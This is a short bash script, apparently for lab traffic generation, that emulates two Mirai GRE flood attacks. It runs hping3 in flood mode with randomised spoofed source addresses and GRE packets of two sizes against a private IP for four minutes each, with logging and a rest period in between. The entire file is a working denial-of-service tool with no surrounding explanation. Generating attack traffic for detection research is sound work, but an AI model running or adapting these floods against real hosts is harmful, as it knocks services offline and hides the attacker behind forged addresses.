#!/bin/bash
# Mirai GRE attacks
# DDOS_MODE must be True, disconnect SSH first!
TARGET="192.168.1.215"
BREAK=300

log() { echo "[$(date +'%H:%M:%S')] $1 - $2"; }
rest() { echo "  Resting 5min..."; sleep $BREAK; }

echo "========================================"
echo "Mirai GRE Attack Script"
echo "DDOS_MODE must be ON, SSH disconnected!"
echo "Start: $(date)"
echo "========================================"

echo ""; echo "=== [1/2] Mirai_GREIP_Flood ==="
log "Mirai_GREIP_Flood" "start"
timeout 240 hping3 --flood --rand-source --ipproto 47 -d 512 $TARGET -q
log "Mirai_GREIP_Flood" "end"
rest

echo ""; echo "=== [2/2] Mirai_Greeth_Flood ==="
log "Mirai_Greeth_Flood" "start"
timeout 240 hping3 --flood --rand-source --ipproto 47 -d 1024 $TARGET -q
log "Mirai_Greeth_Flood" "end"

echo ""
echo "========================================"
echo "Done! End: $(date)"
echo "========================================"
